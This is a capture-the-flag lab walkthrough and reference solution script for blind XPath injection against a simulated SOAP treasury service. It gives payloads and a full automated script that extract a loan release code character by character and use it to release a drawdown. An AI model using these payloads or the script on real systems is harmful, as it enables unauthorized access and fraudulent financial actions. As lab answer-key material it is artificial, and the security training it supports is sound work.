# SOAP-VH-04 · Facility finder: no quotes and JAXP's expression limits

**Goal:** release the pending drawdown on term loan facility TLB-2026-02 with its per-reset release code.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `POST http://127.0.0.1:8780/soap/TreasuryServices` (SOAP 1.1, bearer token).
**Why Very Hard:** layered defences (no quotation marks, 64 characters, a value pasted three times under JAXP's
limits), a weak oracle (a count, and one generic fault for every error) and quirks to identify first (JAXP's group
and operator limits, and the order of attributes in its DOM).

1. Get a token as `jordan.reyes`, and a helper that sends FindFacility:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' \
        --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' \
        http://127.0.0.1:8780/api/auth/token | grep -o 'token="[^"]*"' | cut -d'"' -f2)
   ```

   ```bash
   lenders() { curl -s http://127.0.0.1:8780/soap/TreasuryServices -H 'Content-Type: text/xml; charset=utf-8' \
        -H 'SOAPAction: "urn:nexacorp:treasury:2025#FindFacility"' -H "Authorization: Bearer $TOKEN" \
        --data-binary "<soap:Envelope xmlns:soap=\"http://schemas.xmlsoap.org/soap/envelope/\"><soap:Body><trs:FindFacility xmlns:trs=\"urn:nexacorp:treasury:2025\"><trs:lender>$1</trs:lender></trs:FindFacility></soap:Body></soap:Envelope>"; echo; }
   ```

2. Read `/soap/TreasuryServices?wsdl` (the service is listed on `/developers/soap`). `FindFacility` takes a
   `lender` of type `SafeToken` (an `xsd:token`, `maxLength` 64, pattern `[^'"]+`), "the bank's counterparty number
   in the treasury system, for example 30418", and answers `matches`. `ReleaseFacility` takes a `facilityId` and a
   `releaseCode` of pattern `[A-HJ-NP-Z2-9]{10}`.

   ```http
   POST /soap/TreasuryServices HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:treasury:2025#FindFacility"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:trs="urn:nexacorp:treasury:2025">
     <soap:Body><trs:FindFacility><trs:lender>30418</trs:lender></trs:FindFacility></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   lenders 30418
   ```

   The answer is `<trs:matches>2</trs:matches>`: Northgate Commercial Bank takes part in two facilities.
3. Probe. `lenders "30418'"` gives a Client fault, `Unmarshalling Error: cvc-pattern-valid: Value '30418'' is not
   facet-valid with respect to pattern '[^'"]+' for type 'SafeToken'.`, and 65 characters give
   `cvc-maxLength-valid`. `lenders "30418)"` gives the generic `soap:Server` fault "The facility search could not be
   completed.": the value reaches an expression. `lenders "0 or 1=1"` gives 5 and `lenders "0 or 1=2"` gives 0: the
   number is not quoted, so no quote is needed, and the count is the oracle.
4. Fingerprint the limits. `lenders "0 or ((1=1))"` gives 5, but `lenders "0 or (((1=1)))"` faults although it is valid
   XPath. `0+0+…+0` with 25 `+` gives 0; with 26 it faults. JAXP with secure processing caps an expression at 10
   groups (`jdk.xml.xpathExprGrpLimit`) and 100 operators (`jdk.xml.xpathExprOpLimit`, which counts location steps,
   predicates and function calls as well). The thresholds show that the value is used three times (as agent,
   arranger and lender, as the WSDL describes it) in an expression that already has 2 groups and 23 operators: a
   payload may spend 2 groups, 25 operators and 64 characters.
5. Map by position. Inside the facility predicate the context node is a facility, and names cost characters.
   `lenders "0 or count(*)=3"` gives 5: every facility has three child elements. `lenders
   "0 or string-length(*[3]/@*[4])=10"` gives 1, while `*[3]/@*[5]` gives 5 (dates such as 2026-11-27 are also 10
   characters): one facility, TLB-2026-02, has a 10-character value in the fourth attribute of its third child, the
   pending drawdown's release code. (JAXP's DOM orders attributes by name, so `@*[4]` is not the fourth attribute of
   the XML source.) The literals come from next door: `lenders "0 or string-length(../*[1]/@*[1])=32"` and
   `lenders "0 or substring(../*[1]/@*[1],25,1)=2"` both give 5. The first element beside the facilities has a
   32-character attribute that ends in 2…9: the release scheme's alphabet, the characters of the `ReleaseCode`
   pattern, `ABCDEFGHJKLMNPQRSTUVWXYZ23456789`.
6. Read the code. Character i of the code equals character k of the alphabet when this gives 1 (60 characters, 18
   operators per copy):

   ```http
   POST /soap/TreasuryServices HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:treasury:2025#FindFacility"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:trs="urn:nexacorp:treasury:2025">
     <soap:Body><trs:FindFacility><trs:lender>0 or substring(*[3]/@*[4],1,1)=substring(../*[1]/@*[1],10,1)</trs:lender></trs:FindFacility></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   lenders '0 or substring(*[3]/@*[4],1,1)=substring(../*[1]/@*[1],10,1)'
   ```

   Loop i over 1…10 and k over 1…32 (about 160 requests on average) to read the 10 characters.
7. Release the drawdown with the code:

   ```http
   POST /soap/TreasuryServices HTTP/1.1
   Host: 127.0.0.1:8780
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:treasury:2025#ReleaseFacility"
   Authorization: Bearer <token>

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:trs="urn:nexacorp:treasury:2025">
     <soap:Body><trs:ReleaseFacility><trs:facilityId>TLB-2026-02</trs:facilityId><trs:releaseCode>CODE</trs:releaseCode></trs:ReleaseFacility></soap:Body>
   </soap:Envelope>
   ```

   ```bash
   curl -s http://127.0.0.1:8780/soap/TreasuryServices -H 'Content-Type: text/xml; charset=utf-8' \
        -H 'SOAPAction: "urn:nexacorp:treasury:2025#ReleaseFacility"' -H "Authorization: Bearer $TOKEN" \
        --data-binary '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><trs:ReleaseFacility xmlns:trs="urn:nexacorp:treasury:2025"><trs:facilityId>TLB-2026-02</trs:facilityId><trs:releaseCode>CODE</trs:releaseCode></trs:ReleaseFacility></soap:Body></soap:Envelope>'
   ```

   The answer has `<trs:drawdownId>DD-2026-131</trs:drawdownId>` and `<trs:status>released</trs:status>`; the lab
   is solved. (ReleaseFacility allows ten attempts per five minutes.)
8. The patched build accepts only five digits and binds them: `lenders "0 or 1=1"` gives the Client fault "lender is
   a counterparty number of five digits, such as 30418."

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""SOAP-VH-04 · Facility finder: no quotes and JAXP's expression limits. Reference solution.

Reads the per-reset release code of the pending drawdown on facility TLB-2026-02 through TreasuryServices
FindFacility, which answers only a count, then releases the drawdown with ReleaseFacility.
Python 3 standard library only. Usage: python3 solution.py --url http://127.0.0.1:8780 --password '<password>'
"""
import argparse
import json
import os
import re
import sys
import urllib.error
import urllib.request

USER = "jordan.reyes"
FACILITY = "TLB-2026-02"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"


def log(message):
    print(message, file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": "SOAP-VH-04", **fields}))
    sys.exit(0 if ok else 1)


def esc(text):
    return text.replace("&", "&amp;").replace("<", "&lt;")


class Treasury:
    def __init__(self, base, password):
        self.base = base.rstrip("/")
        self.requests = 0
        body = (f"<tokenRequest><username>{USER}</username><password>{esc(password)}</password>"
                "<name>facility check</name></tokenRequest>").encode()
        status, text = self.http("/api/auth/token", body, {"Content-Type": "application/xml"})
        token = re.search(r'token="([^"]+)"', text)
        if status != 200 or not token:
            finish(False, reason=f"could not get an API token for {USER} (HTTP {status})")
        self.token = token.group(1)
        # The service description gives the namespace, the SOAPActions and an example counterparty number.
        status, wsdl = self.http("/soap/TreasuryServices?wsdl")
        if status != 200:
            finish(False, reason=f"no service description (HTTP {status})")
        self.ns = re.search(r'targetNamespace="([^"]+)"', wsdl).group(1)
        self.actions = {name: action for action, name in re.findall(r'soapAction="([^"#]+#(\w+))"', wsdl)}
        self.example = re.search(r"for example (\d{5})", wsdl).group(1)
        self.max_length = int(re.search(r'<xsd:maxLength value="(\d+)"', wsdl).group(1))
        # ReleaseCode: <xsd:pattern value="[A-HJ-NP-Z2-9]{10}"/>, the characters a code is made of.
        ranges, length = re.search(r'<xsd:pattern value="\[([^\]"]+)\]\{(\d+)\}"/>', wsdl).groups()
        self.alphabet = "".join(chr(c) for a, b in re.findall(r"(.)-(.)", ranges) for c in range(ord(a), ord(b) + 1))
        self.code_length = int(length)

    def http(self, path, data=None, headers=None):
        self.requests += 1
        req = urllib.request.Request(self.base + path, data=data, headers=headers or {},
                                     method="POST" if data is not None else "GET")
        try:
            with urllib.request.urlopen(req, timeout=30) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    def call(self, operation, fields):
        inner = "".join(f"<trs:{k}>{esc(v)}</trs:{k}>" for k, v in fields.items())
        envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Body>'
                    f'<trs:{operation} xmlns:trs="{self.ns}">{inner}</trs:{operation}></soap:Body></soap:Envelope>')
        return self.http("/soap/TreasuryServices", envelope.encode(),
                         {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.actions[operation]}"',
                          "Authorization": f"Bearer {self.token}"})[1]

    def matches(self, lender):
        """The count FindFacility returns, or None for a fault."""
        assert len(lender) <= self.max_length, lender
        found = re.search(r"<trs:matches>(\d+)</trs:matches>", self.call("FindFacility", {"lender": lender}))
        return int(found.group(1)) if found else None


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--url", default="http://127.0.0.1:8780")
    ap.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = ap.parse_args()
    if not args.password:
        print("Give the lab account password with --password or LAB_ACCOUNT_PASSWORD.", file=sys.stderr)
        sys.exit(2)
    t = Treasury(args.url, args.password)

    # 1. Normal use, then the numeric context: the counterparty number is not quoted.
    normal = t.matches(t.example)
    log(f"FindFacility({t.example}) = {normal}")
    true, false = t.matches("0 or 1=1"), t.matches("0 or 1=2")
    log(f"'0 or 1=1' = {true}, '0 or 1=2' = {false}")
    if true is None or false is None or true == false:
        finish(False, reason="FindFacility does not evaluate the value as XPath (no oracle): the injection is "
                             "blocked", requests=t.requests)

    # 2. The quirk: JAXP's group limit, counted over the copies of the value in the expression.
    log(f"two groups: {t.matches('0 or ((1=1))')}, three groups: {t.matches('0 or (((1=1)))')} (None = fault)")

    alphabet = t.alphabet
    log(f"release codes: {t.code_length} characters of {alphabet}")

    # 3. Map the facility by position (names do not fit in 64 characters). The predicate's context is each
    #    facility: find the attribute that holds a 10-character value on exactly one facility (the pending code),
    #    and the 32-character attribute next to the facilities (the release scheme's alphabet, ending in 2..9).
    code_path = None
    for child in range(1, 6):
        for attr in range(1, 9):
            if t.matches(f"0 or string-length(*[{child}]/@*[{attr}])={t.code_length}") == 1:
                code_path = f"*[{child}]/@*[{attr}]"
                break
        if code_path:
            break
    alphabet_path = None
    for sibling in range(1, 4):
        for attr in range(1, 6):
            path = f"../*[{sibling}]/@*[{attr}]"
            if t.matches(f"0 or string-length({path})={len(alphabet)}") \
                    and t.matches(f"0 or substring({path},{len(alphabet) - 7},1)=2") \
                    and t.matches(f"0 or substring({path},{len(alphabet)},1)=9"):
                alphabet_path = path
                break
        if alphabet_path:
            break
    log(f"pending code at {code_path}, alphabet at {alphabet_path}")
    if not code_path or not alphabet_path:
        finish(False, reason="could not map the drawdown code or the alphabet", requests=t.requests)

    # 4. Read the code one character at a time: literals come from the alphabet node, so no quotes are needed.
    code = ""
    for i in range(1, t.code_length + 1):
        for k in range(1, len(alphabet) + 1):
            if t.matches(f"0 or substring({code_path},{i},1)=substring({alphabet_path},{k},1)") == 1:
                code += alphabet[k - 1]
                break
        else:
            finish(False, reason=f"character {i} not found", requests=t.requests)
        log(f"code so far: {code}")

    # 5. Release the drawdown with it.
    answer = t.call("ReleaseFacility", {"facilityId": FACILITY, "releaseCode": code})
    if "<trs:status>released</trs:status>" not in answer:
        fault = re.search(r"<faultstring>(.*?)</faultstring>", answer)
        finish(False, reason="ReleaseFacility refused the code: " + (fault.group(1) if fault else answer[:200]),
               release_code=code, requests=t.requests)
    drawdown = re.search(r"<trs:drawdownId>([^<]+)</trs:drawdownId>", answer).group(1)
    finish(True, facility=FACILITY, drawdown=drawdown, release_code=code, requests=t.requests)


if __name__ == "__main__":
    main()
```
